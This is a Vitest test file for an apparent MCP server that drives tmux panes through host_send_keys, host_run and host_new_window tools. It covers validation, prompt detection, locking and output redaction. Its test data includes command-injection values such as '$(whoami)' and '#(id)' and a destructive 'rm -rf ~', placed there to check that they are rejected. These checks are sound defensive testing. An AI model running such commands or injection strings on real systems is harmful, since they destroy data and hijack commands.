import { readFileSync } from "node:fs";
import { afterEach, describe, expect, it } from "vitest";
import { BUSY_MESSAGE, MAX_CONCURRENT_RUNS } from "../src/server.js";
import {
  capturePaneArgs,
  cursorLineArgs,
  isInteractiveShell,
  isKeyName,
  LIST_PANES_ARGS,
  NEW_WINDOW_FORMAT,
  newWindowArgs,
  PANE_FORMAT,
  PANE_LIST_FORMAT,
  paneInfoArgs,
  parsePaneInfo,
  parsePaneRows,
  parseProcesses,
  type PaneRow,
  PROCESS_LIST_ARGS,
  programName,
  resolveSession,
  resolveTarget,
  sendKeyArgs,
  shellName,
  terminalState,
  type TmuxExec,
} from "../src/tmux.js";
import { hasUnsafeCharacters, isValidWindowName } from "../src/validate.js";
import { connect, start, structured, type Running } from "./helpers.js";

type Run = { target: string; text: string; truncated: boolean; timedOut: boolean };

/** Targets that must never reach tmux, including tmux format and `#()` job syntax. */
const hostileTargets = ["foo; rm -rf ~", "$(whoami)", "`id`", "a b", "a\nb", "", "x".repeat(65), "#{host}", "#(id)", "main#{host}"];
const unsafeText = ["a\nb", "a\tb", "a\rb", "\u001b[A", "\u0000", "\u007f", "\u0085", "\u009b", "‮", "⁦", "​", "‍", "﻿", " ", " "];
const fastWait = { timeoutMs: 200, pollMs: 5, settleMs: 0, promptWaitMs: 100, promptGapMs: 1, typedWaitMs: 50 };
const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

/** What one read of a pane shows. Unset fields default to a drawn `$ ` prompt on row 0 owned by the shell. */
interface Screen {
  /** The terminal's foreground process group; the shell's pid by default, negative when ps fails. */
  fg?: number;
  x?: number;
  y?: number;
  hist?: number;
  line?: string;
  /** Programs other than the shell in the foreground group, as a shell without job control runs them. */
  others?: string[];
}

interface PaneSpec {
  id: string;
  pid: number;
  command?: string;
  /** The pane process's command line as ps shows it; `-zsh` (an interactive login shell) by default. */
  args?: string;
  inMode?: boolean;
  /** What the pane's process has open as standard input; its terminal (`/dev/ttys<id>`) by default. */
  stdin?: string;
  /** Screens before the command is typed, one per pane read; the last repeats. */
  before?: Screen[];
  /** The screen once the command is typed; by default the prompt with the command after it. */
  typed?: Screen;
  /** Screens after Enter, one per pane read; the last repeats. By default a new prompt on row 1. */
  afterEnter?: Screen[];
}

/**
 * Where a fake pane sits, from its key: `session[:window[.pane]]`, where a window that is not an
 * index is a window name at index 0. Windows are named `zsh` unless the key names them.
 */
function layout(panes: Record<string, PaneSpec>): string {
  const sessionIds = new Map<string, string>();
  const windowIds = new Map<string, string>();
  const seen = new Set<string>();
  const rows: string[] = [];
  for (const [key, pane] of Object.entries(panes)) {
    if (seen.has(pane.id)) continue;
    seen.add(pane.id);
    const colon = key.indexOf(":");
    const session = colon === -1 ? key : key.slice(0, colon);
    const [windowPart = "0", paneIndex = "0"] = (colon === -1 ? "0" : key.slice(colon + 1)).split(".");
    const numeric = /^\d+$/.test(windowPart);
    const windowIndex = numeric ? windowPart : "0";
    const windowName = numeric ? "zsh" : windowPart;
    if (!sessionIds.has(session)) sessionIds.set(session, `$${sessionIds.size}`);
    const windowKey = `${session}:${windowIndex}`;
    const firstWindow = !windowIds.has(windowKey) && ![...windowIds.keys()].some((k) => k.startsWith(`${session}:`));
    if (!windowIds.has(windowKey)) windowIds.set(windowKey, `@${windowIds.size}`);
    const fields = [pane.id, paneIndex, 1, windowIds.get(windowKey), windowIndex, firstWindow ? 1 : 0];
    rows.push([...fields, sessionIds.get(session), session, windowName].join("\t"));
  }
  return rows.map((row) => `${row}\n`).join("");
}

/**
 * A fake tmux and ps for panes addressed by pane id, listed by `list-panes -a` from their keys
 * (see `layout`). Each `display-message` read moves
 * the pane on to its next screen; ps and the cursor-line capture answer from the current screen.
 * Every tmux call is recorded with the time it started and ended, so tests can tell sequential
 * calls from overlapping ones.
 */
function fakeHost(panes: Record<string, PaneSpec>, opts: { capture?: string; latencyMs?: number } = {}) {
  const calls: string[][] = [];
  const psCalls: string[][] = [];
  const spans: { args: string[]; start: number; end: number }[] = [];
  type Phase = { name: "before" | "typed" | "after"; reads: number; text: string; screen: Screen };
  const phases = new Map<string, Phase>();
  const byId = new Map(Object.values(panes).map((pane) => [pane.id, pane]));
  const find = (target: string) => byId.get(target);
  const tty = (pane: PaneSpec) => `ttys${pane.id.slice(1)}`;
  const phaseOf = (pane: PaneSpec) => {
    let phase = phases.get(pane.id);
    if (!phase) {
      phase = { name: "before", reads: 0, text: "", screen: {} };
      phases.set(pane.id, phase);
    }
    return phase;
  };
  const pick = (screens: Screen[], index: number) => screens[Math.min(index, screens.length - 1)]!;
  const nextScreen = (pane: PaneSpec): Screen => {
    const phase = phaseOf(pane);
    const index = phase.reads;
    phase.reads += 1;
    if (phase.name === "before") return pick(pane.before ?? [{}], index);
    if (phase.name === "typed") return pane.typed ?? { x: 2 + phase.text.length, line: `$ ${phase.text}` };
    return pick(pane.afterEnter ?? [{ y: 1 }], index);
  };

  const tmux: TmuxExec = async (args) => {
    calls.push(args);
    const startTime = performance.now();
    if (opts.latencyMs) await sleep(opts.latencyMs);
    spans.push({ args, start: startTime, end: performance.now() });
    const target = args[args.indexOf("-t") + 1] ?? "";
    const pane = find(target);
    switch (args[0]) {
      case "display-message": {
        if (!pane) return { stdout: "", code: 1 };
        const screen = nextScreen(pane);
        phaseOf(pane).screen = screen;
        const fields = [pane.id, pane.pid, pane.inMode ? 1 : 0, screen.x ?? 2, screen.y ?? 0, screen.hist ?? 0, `/dev/${tty(pane)}`];
        return { stdout: `${fields.join("\t")}\t${pane.command ?? "zsh"}\n`, code: 0 };
      }
      case "list-panes": {
        return { stdout: layout(panes), code: 0 };
      }
      case "send-keys": {
        if (!pane) return { stdout: "", code: 1 };
        const phase = phaseOf(pane);
        if (args.includes("-l") && phase.name === "before") Object.assign(phase, { name: "typed", reads: 0, text: args.at(-1) });
        if (args.at(-1) === "Enter" && phase.name === "typed") Object.assign(phase, { name: "after", reads: 0 });
        return { stdout: "", code: 0 };
      }
      case "capture-pane":
        if (!pane) return { stdout: "", code: 1 };
        if (args.includes("-E")) return { stdout: `${phaseOf(pane).screen.line ?? "$ "}\n`, code: 0 };
        return { stdout: opts.capture ?? "$\n", code: 0 };
      case "new-window":
        return /^\$\d+$/.test(target) ? { stdout: "main:4\n", code: 0 } : { stdout: "", code: 1 };
      default:
        return { stdout: "", code: 1 };
    }
  };

  /** Lists each pane's own process (gone when its screen's group is negative) and the other programs in its group. */
  const ps: TmuxExec = async (args) => {
    psCalls.push(args);
    const rows = ["    1     1     0 ??       /sbin/launchd"];
    for (const pane of byId.values()) {
      const screen = phaseOf(pane).screen;
      const group = screen.fg ?? pane.pid;
      if (group < 0) continue;
      rows.push(`${pane.pid} ${pane.pid} ${group} ${tty(pane)} ${pane.args ?? "-zsh"}`);
      (screen.others ?? []).forEach((name, i) => rows.push(`${pane.pid + 1000 + i} ${group} ${group} ${tty(pane)} ${name}`));
    }
    return { stdout: rows.map((row) => `${row}\n`).join(""), code: 0 };
  };

  /** Names each pane process's standard input, by pid. */
  const stdinOf = async (pid: number) => {
    const pane = [...byId.values()].find((candidate) => candidate.pid === pid);
    return pane && (pane.stdin ?? `/dev/${tty(pane)}`);
  };

  /** The send-keys calls made to pane `id`, as their last argument. */
  const sent = (id: string) => calls.filter((call) => call[0] === "send-keys" && call[2] === id).map((call) => call.at(-1));

  return { tmux, ps, stdinOf, calls, psCalls, spans, sent };
}

const display = (target: string) => paneInfoArgs(target);
/** The calls that resolve a target to pane `id` and read it. */
const resolveCalls = (id: string) => [LIST_PANES_ARGS, display(id)];

describe("argument building", () => {
  it("sends a tmux key name as a key after --", () => {
    expect(sendKeyArgs("%1", "Enter")).toEqual(["send-keys", "-t", "%1", "--", "Enter"]);
    expect(sendKeyArgs("%3", "C-c")).toEqual(["send-keys", "-t", "%3", "--", "C-c"]);
  });

  it("sends anything else as literal text with -l after --, format syntax included", () => {
    expect(sendKeyArgs("%1", "ls -la")).toEqual(["send-keys", "-t", "%1", "-l", "--", "ls -la"]);
    expect(sendKeyArgs("%1", "foo; rm -rf ~")).toEqual(["send-keys", "-t", "%1", "-l", "--", "foo; rm -rf ~"]);
    expect(sendKeyArgs("%1", "-t other")).toEqual(["send-keys", "-t", "%1", "-l", "--", "-t other"]);
    // send-keys does not expand formats without -F; the integration test checks this on a real tmux.
    expect(sendKeyArgs("%1", "#{host} #(id)")).toEqual(["send-keys", "-t", "%1", "-l", "--", "#{host} #(id)"]);
  });

  it("knows the allowlisted key names and nothing else, as the app's approval card does", () => {
    // The app mirrors isKeyName (AgentHostKeys.isKeyName) and passes the same vectors.
    const vectors: { keys: string[]; text: string[] } = JSON.parse(
      readFileSync(new URL("./key-name-vectors.json", import.meta.url), "utf8"),
    );
    expect(vectors.keys.length).toBeGreaterThan(20);
    for (const key of vectors.keys) expect(isKeyName(key), key).toBe(true);
    for (const text of vectors.text) expect(isKeyName(text), text).toBe(false);
  });

  it("uses constant -F formats and a numeric capture range", () => {
    expect(paneInfoArgs("main")).toEqual(["display-message", "-p", "-t", "main", PANE_FORMAT]);
    expect(PANE_FORMAT).toBe(
      "#{pane_id}\t#{pane_pid}\t#{pane_in_mode}\t#{cursor_x}\t#{cursor_y}\t#{history_size}\t#{pane_tty}\t#{pane_current_command}",
    );
    expect(LIST_PANES_ARGS).toEqual(["list-panes", "-a", "-F", PANE_LIST_FORMAT]);
    expect(PANE_LIST_FORMAT).toBe(
      "#{pane_id}\t#{pane_index}\t#{pane_active}\t#{window_id}\t#{window_index}\t#{window_active}\t" +
        "#{session_id}\t#{session_name}\t#{window_name}",
    );
    expect(PROCESS_LIST_ARGS).toEqual(["-A", "-o", "pid=,pgid=,tpgid=,tty=,args="]);
    expect(cursorLineArgs("%1", 7)).toEqual(["capture-pane", "-p", "-t", "%1", "-S", "7", "-E", "7"]);
    expect(NEW_WINDOW_FORMAT).toBe("#{session_name}:#{window_index}");
    expect(capturePaneArgs("%1", 60)).toEqual(["capture-pane", "-p", "-J", "-t", "%1", "-S", "-60"]);
  });

  it("builds new-window arguments with and without a name", () => {
    expect(newWindowArgs("main")).toEqual(["new-window", "-d", "-P", "-F", NEW_WINDOW_FORMAT, "-t", "main"]);
    expect(newWindowArgs("main", "logs")).toEqual([
      "new-window", "-d", "-P", "-F", NEW_WINDOW_FORMAT, "-t", "main", "-n", "logs",
    ]);
  });
});

describe("text validation", () => {
  it("flags controls (C0, DEL, C1), format characters and line separators", () => {
    for (const text of unsafeText) expect(hasUnsafeCharacters(`ok${text}ok`), JSON.stringify(text)).toBe(true);
  });

  it("allows ordinary text in any script", () => {
    for (const text of ["echo 'hi' | wc -c; é", "日本語", "naïve café", "🙂", "#{host}"]) {
      expect(hasUnsafeCharacters(text), text).toBe(false);
    }
  });

  it("accepts ordinary window names and rejects #, leading dashes, unsafe characters and long names", () => {
    for (const name of ["build", "my window", "logs-2", "x".repeat(64)]) expect(isValidWindowName(name), name).toBe(true);
    for (const name of ["", "-d", "#{host}", "#(id)", "a#b", "x".repeat(65), ...unsafeText.map((t) => `a${t}b`)]) {
      expect(isValidWindowName(name), JSON.stringify(name)).toBe(false);
    }
  });
});

describe("pane parsing", () => {
  it("parses pane info and normalizes shell names", () => {
    expect(parsePaneInfo("%3\t123\t0\t2\t5\t40\t/dev/ttys004\t-zsh\n")).toEqual({
      id: "%3", pid: 123, inMode: false, cursorX: 2, cursorY: 5, historySize: 40, tty: "ttys004", command: "-zsh",
    });
    expect(parsePaneInfo("%3\t123\t0\t0\t0\t0\t/dev/pts/3\tbash")?.tty).toBe("pts/3");
    expect(parsePaneInfo("%3\t123\t1\t0\t0\t0\t/dev/ttys1\tbash\n")?.inMode).toBe(true);
    expect(parsePaneInfo("%3\t123\t0\t0\t0\t0\t/dev/ttys1\ta\tb")?.command).toBe("a\tb");
    expect(parsePaneInfo("")).toBeUndefined();
    expect(parsePaneInfo("x\t1\t0\t0\t0\t0\t/dev/ttys1\tzsh")).toBeUndefined();
    expect(parsePaneInfo("%3\t123\t0\tzsh")).toBeUndefined();
    expect(shellName("-zsh")).toBe("zsh");
    expect(shellName("/bin/bash")).toBe("bash");
    expect(shellName("vim")).toBeUndefined();
  });
});

describe("host_send_keys", () => {
  let running: Running;
  afterEach(() => running.close());

  it("resolves the pane, then sends each item to it in order", async () => {
    const host = fakeHost({ "main:1": { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const result = await client.callTool({
      name: "host_send_keys",
      arguments: { target: "main:1", keys: ["git status", "Enter", "C-c", "#{host} #(id)"] },
    });

    expect(result.isError).toBeFalsy();
    expect(structured(result)).toEqual({ ok: true });
    expect(host.calls).toEqual([
      ...resolveCalls("%1"),
      ["send-keys", "-t", "%1", "-l", "--", "git status"],
      ["send-keys", "-t", "%1", "--", "Enter"],
      ["send-keys", "-t", "%1", "--", "C-c"],
      ["send-keys", "-t", "%1", "-l", "--", "#{host} #(id)"],
    ]);
    await client.close();
  });

  it("rejects hostile targets, unsafe text and oversized input without running tmux", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const cases: Record<string, unknown>[] = [
      ...hostileTargets.map((target) => ({ target, keys: ["ls"] })),
      ...unsafeText.map((text) => ({ target: "main", keys: [`ls${text}`] })),
      { target: "main", keys: [""] },
      { target: "main", keys: [] },
      { target: "main", keys: Array.from({ length: 65 }, () => "a") },
      { target: "main", keys: ["x".repeat(4097)] },
    ];
    for (const args of cases) {
      const result = await client.callTool({ name: "host_send_keys", arguments: args });
      expect(result.isError, JSON.stringify(args).slice(0, 80)).toBe(true);
    }
    expect(host.calls).toEqual([]);
    await client.close();
  });

  it("accepts the bounds exactly", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const many = await client.callTool({
      name: "host_send_keys",
      arguments: { target: "main", keys: Array.from({ length: 64 }, () => "a") },
    });
    const long = await client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["x".repeat(4096)] } });

    expect(many.isError).toBeFalsy();
    expect(long.isError).toBeFalsy();
    expect(host.calls.filter((call) => call[0] === "send-keys")).toHaveLength(65);
    await client.close();
  });

  it("reports an error for a pane that does not exist", async () => {
    const host = fakeHost({});
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_send_keys", arguments: { target: "gone", keys: ["a", "Enter"] } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("No such target: gone");
    expect(host.calls).toEqual([LIST_PANES_ARGS]);
    await client.close();
  });

  it("refuses a pane in copy mode, where keys would go to copy-mode bindings", async () => {
    const host = fakeHost({ copy: { id: "%1", pid: 100, inMode: true } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_send_keys", arguments: { target: "copy", keys: ["q", "Enter"] } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("copy mode");
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });
});

describe("host_run", () => {
  let running: Running;
  afterEach(() => running.close());

  it("clears the line, types the command, presses Enter, waits for the job and the next prompt, then captures", async () => {
    const host = fakeHost(
      { "main:1.0": { id: "%2", pid: 200, afterEnter: [{ fg: 201 }, { fg: 201 }, { y: 2, x: 0 }, { y: 2 }] } },
      { capture: "$ make\nbuilt\n$\n" },
    );
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main:1.0", command: "make" } });

    expect(result.isError).toBeFalsy();
    expect(structured<Run>(result)).toEqual({ target: "main:1.0", text: "$ make\nbuilt\n$", truncated: false, timedOut: false });
    expect(host.calls.slice(0, 2)).toEqual(resolveCalls("%2"));
    expect(host.sent("%2")).toEqual(["C-u", "make", "Enter"]);
    expect(host.calls.filter((call) => call[0] === "send-keys")[1]).toEqual(["send-keys", "-t", "%2", "-l", "--", "make"]);
    expect(host.calls.at(-1)).toEqual(["capture-pane", "-p", "-J", "-t", "%2", "-S", "-60"]);
    expect(host.psCalls.length).toBeGreaterThan(0);
    expect(host.psCalls.every((call) => call.join(" ") === PROCESS_LIST_ARGS.join(" "))).toBe(true);
    await client.close();
  });

  it("waits for a prompt that is still being drawn before typing", async () => {
    // A shell expanding PS1 (a git prompt, say) owns the terminal with the cursor at column 0.
    const drawing = { x: 0, line: "" };
    const host = fakeHost({ main: { id: "%1", pid: 100, before: [drawing, drawing, drawing, drawing, {}] } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "ls" } });

    expect(result.isError).toBeFalsy();
    const firstSend = host.calls.findIndex((call) => call[0] === "send-keys");
    const readsBefore = host.calls.slice(0, firstSend).filter((call) => call[0] === "display-message").length;
    expect(readsBefore).toBeGreaterThanOrEqual(6);
    await client.close();
  });

  it("refuses a pane whose prompt never settles", async () => {
    let tick = 0;
    const host = fakeHost({
      drawing: { id: "%1", pid: 100, before: [{ x: 0, line: "" }] },
      ticking: { id: "%2", pid: 200, before: Array.from({ length: 1000 }, () => ({ line: `$ ${tick++}` })) },
    });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    for (const target of ["drawing", "ticking"]) {
      const result = await client.callTool({ name: "host_run", arguments: { target, command: "ls" } });
      expect(result.isError, target).toBe(true);
      expect(JSON.stringify(result.content)).toContain("has not settled");
    }
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });

  it("finishes a builtin once the screen moves on to a settled prompt, without any job", async () => {
    const host = fakeHost({
      main: { id: "%1", pid: 100, afterEnter: [{ x: 0, y: 1, line: "" }, { x: 0, y: 1, line: "" }, { y: 1 }] },
    });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 5_000 } });
    const client = await connect(running);

    const started = Date.now();
    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "cd /tmp" } });

    expect(structured<Run>(result).timedOut).toBe(false);
    expect(Date.now() - started).toBeLessThan(2_000);
    expect(host.psCalls.length).toBeGreaterThan(0);
    await client.close();
  });

  it("finishes a builtin in a full scrollback, where only the cursor line changes", async () => {
    // Bottom row, history at its limit: row and history stay put; the line goes from "$ cd /tmp" to "$ ".
    const bottom = { y: 23, hist: 2000 };
    const host = fakeHost({
      main: { id: "%1", pid: 100, before: [bottom], typed: { ...bottom, x: 9, line: "$ cd /tmp" }, afterEnter: [bottom] },
    });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 5_000 } });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "cd /tmp" } });

    expect(structured<Run>(result).timedOut).toBe(false);
    await client.close();
  });

  it("does not finish while the screen still shows the typed line or the next prompt is being drawn", async () => {
    const typed = { x: 7, line: "$ sleep" };
    const host = fakeHost({
      main: {
        id: "%1",
        pid: 100,
        typed,
        afterEnter: [typed, typed, typed, { x: 0, y: 1, line: "" }, { x: 0, y: 1, line: "" }, { y: 1 }],
      },
    });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 5_000 } });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "sleep" } });

    expect(structured<Run>(result).timedOut).toBe(false);
    const enter = host.calls.findIndex((call) => call.at(-1) === "Enter");
    const readsAfter = host.calls.slice(enter).filter((call) => call[0] === "display-message").length;
    // Three typed-line reads, two drawing reads, then two matching prompt reads.
    expect(readsAfter).toBeGreaterThanOrEqual(7);
    await client.close();
  });

  it("refuses a pane whose shell is running a script, even though tmux names the command bash", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, command: "bash", before: [{ fg: 150 }] } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "ls" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("busy");
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });

  it("refuses a pane running a program that is not a shell, or in copy mode", async () => {
    const host = fakeHost({ vim: { id: "%1", pid: 100, command: "vim" }, copy: { id: "%2", pid: 200, inMode: true } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const vim = await client.callTool({ name: "host_run", arguments: { target: "vim", command: "ls" } });
    const copy = await client.callTool({ name: "host_run", arguments: { target: "copy", command: "ls" } });

    expect(vim.isError).toBe(true);
    expect(JSON.stringify(vim.content)).toContain("vim");
    expect(copy.isError).toBe(true);
    expect(JSON.stringify(copy.content)).toContain("copy mode");
    expect(host.calls.filter((call) => call[0] === "send-keys")).toEqual([]);
    await client.close();
  });

  it("treats a login shell name as a shell", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, command: "-bash" } }, { capture: "$ echo hi\nhi\n" });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "echo hi" } });

    expect(structured<Run>(result)).toEqual({ target: "main", text: "$ echo hi\nhi", truncated: false, timedOut: false });
    await client.close();
  });

  it("reports timedOut and still captures when the command outlives the wait", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [{ fg: 101 }] } }, { capture: "$ sleep 999\n" });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "sleep 999" } });

    expect(result.isError).toBeFalsy();
    expect(structured<Run>(result)).toEqual({ target: "main", text: "$ sleep 999", truncated: false, timedOut: true });
    await client.close();
  });

  it("reports an error when the shell exits while the command runs", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [{ fg: 101 }, { fg: -1 }] } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "exit" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("closed");
    await client.close();
  });

  it("redacts the capture", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } }, { capture: "$ env\nGITHUB_TOKEN=abc123xyz\n" });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "main", command: "env" } });

    expect(structured<Run>(result).text).toBe("$ env\nGITHUB_TOKEN=[redacted]");
    await client.close();
  });

  it("reports an error when the pane does not exist", async () => {
    const host = fakeHost({});
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const result = await client.callTool({ name: "host_run", arguments: { target: "nope", command: "ls" } });

    expect(result.isError).toBe(true);
    expect(JSON.stringify(result.content)).toContain("No such target: nope");
    expect(host.calls).toEqual([LIST_PANES_ARGS]);
    await client.close();
  });

  it("rejects hostile targets, unsafe text and oversized commands without running tmux", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: fastWait });
    const client = await connect(running);

    const cases = [
      ...hostileTargets.map((target) => ({ target, command: "ls" })),
      ...unsafeText.map((text) => ({ target: "main", command: `ls${text}rm -rf ~` })),
      { target: "main", command: "" },
      { target: "main", command: "x".repeat(4097) },
    ];
    for (const args of cases) {
      const result = await client.callTool({ name: "host_run", arguments: args });
      expect(result.isError, JSON.stringify(args).slice(0, 80)).toBe(true);
    }
    expect(host.calls).toEqual([]);
    await client.close();
  });
});

describe("pane locking and cancellation", () => {
  let running: Running;
  afterEach(() => running.close());

  const sends = (spans: { args: string[]; start: number; end: number }[], pane: string) =>
    spans.filter((span) => span.args[0] === "send-keys" && span.args[2] === pane);

  it("runs two calls on one pane one after the other, even through different targets", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 }, "main:0.0": { id: "%1", pid: 100 } }, { latencyMs: 15 });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    await Promise.all([
      client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["a", "b", "c"] } }),
      client.callTool({ name: "host_send_keys", arguments: { target: "main:0.0", keys: ["x", "y", "z"] } }),
    ]);

    const order = sends(host.spans, "%1").map((span) => span.args.at(-1));
    expect(["abcxyz", "xyzabc"]).toContain(order.join(""));
    await client.close();
  });

  it("runs calls on two panes in parallel", async () => {
    const host = fakeHost({ one: { id: "%1", pid: 100 }, two: { id: "%2", pid: 200 } }, { latencyMs: 15 });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    await Promise.all([
      client.callTool({ name: "host_send_keys", arguments: { target: "one", keys: ["a", "b", "c"] } }),
      client.callTool({ name: "host_send_keys", arguments: { target: "two", keys: ["x", "y", "z"] } }),
    ]);

    const one = sends(host.spans, "%1");
    const two = sends(host.spans, "%2");
    // Each pane's first send starts before the other pane's last send ends: they overlapped.
    expect(one[0]!.start).toBeLessThan(two.at(-1)!.end);
    expect(two[0]!.start).toBeLessThan(one.at(-1)!.end);
    await client.close();
  });

  it("holds the pane through host_run, so keys sent meanwhile wait for it", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [{ fg: 101 }, { fg: 101 }, { fg: 101 }, { y: 1 }] } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 5_000, pollMs: 10 } });
    const client = await connect(running);

    const run = client.callTool({ name: "host_run", arguments: { target: "main", command: "make" } });
    while (!host.calls.some((call) => call.at(-1) === "Enter")) await sleep(2);
    const keys = client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["later"] } });
    await Promise.all([run, keys]);

    const capture = host.calls.findIndex((call) => call[0] === "capture-pane" && !call.includes("-E"));
    const later = host.calls.findIndex((call) => call.at(-1) === "later");
    expect(capture).toBeGreaterThan(-1);
    expect(later).toBeGreaterThan(capture);
    await client.close();
  });

  it("stops polling and releases the pane when the client disconnects", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100, afterEnter: [{ fg: 101 }] } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 30_000, pollMs: 10 } });
    const client = await connect(running);
    // A disconnect closes the HTTP request; the SDK's own cancel notification would not reach a
    // stateless server's handler, so the test drops the connection the way a timed-out client does.
    const leaving = await connect(running);

    const run = leaving.callTool({ name: "host_run", arguments: { target: "main", command: "sleep 999" } });
    while (!host.calls.some((call) => call.at(-1) === "Enter") || host.psCalls.length < 6) await sleep(2);
    await leaving.close();
    await expect(run).rejects.toThrow();
    await sleep(50);
    const pollsAfterAbort = host.psCalls.length;
    await sleep(100);
    expect(host.psCalls.length).toBe(pollsAfterAbort);
    expect(host.calls.some((call) => call[0] === "capture-pane" && !call.includes("-E"))).toBe(false);

    // The lock is free again, so a new call on the pane goes straight through.
    const keys = await client.callTool({ name: "host_send_keys", arguments: { target: "main", keys: ["q"] } });
    expect(keys.isError).toBeFalsy();
    await client.close();
  });

  it(`refuses more than ${MAX_CONCURRENT_RUNS} host_run calls at once, and frees the slots afterwards`, async () => {
    const panes = Object.fromEntries(
      Array.from({ length: 6 }, (_, i) => [`p${i}`, { id: `%${i}`, pid: 100 + i, afterEnter: [{ fg: 1 }] as Screen[] }]),
    );
    const host = fakeHost(panes);
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf, runWait: { ...fastWait, timeoutMs: 30_000, pollMs: 10 } });
    const client = await connect(running);
    const leaving = await Promise.all(Array.from({ length: MAX_CONCURRENT_RUNS }, () => connect(running)));

    const runs = leaving.map((other, i) =>
      other.callTool({ name: "host_run", arguments: { target: `p${i}`, command: "sleep 999" } }),
    );
    while (host.calls.filter((call) => call.at(-1) === "Enter").length < MAX_CONCURRENT_RUNS) await sleep(2);

    const extra = await client.callTool({ name: "host_run", arguments: { target: "p5", command: "ls" } });
    expect(extra.isError).toBe(true);
    expect(JSON.stringify(extra.content)).toContain(BUSY_MESSAGE);

    await Promise.all(leaving.map((other) => other.close()));
    await Promise.allSettled(runs);
    await sleep(50);
    panes.p5!.afterEnter = [{ y: 1 }];
    const after = await client.callTool({ name: "host_run", arguments: { target: "p5", command: "ls" } });
    expect(after.isError).toBeFalsy();
    await client.close();
  });
});

describe("host_new_window", () => {
  let running: Running;
  afterEach(() => running.close());

  it("creates a window and returns it as session:index", async () => {
    const host = fakeHost({ main: { id: "%1", pid: 100 } });
    running = await start(host.tmux, { ps: host.ps, stdinOf: host.stdinOf });
    const client = await connect(running);

    const unnamed = await client.callTool({ name: "host_new_window", arguments: { session: "main" } });
    const named = await client.callTool({ name: "host_new_window", arguments: { session: "main", name: "logs" } });

    expect(structured(unnamed)).toEqual({ window: "main:4" });
    expect(structured(named)).toEqual({ window: "main:4" });
    expect(host.calls).toEqual([LIST_PANES_ARGS, newWindowArgs("$0"), LIST_PANES_ARGS, newWindowArgs("$0", "logs")]);
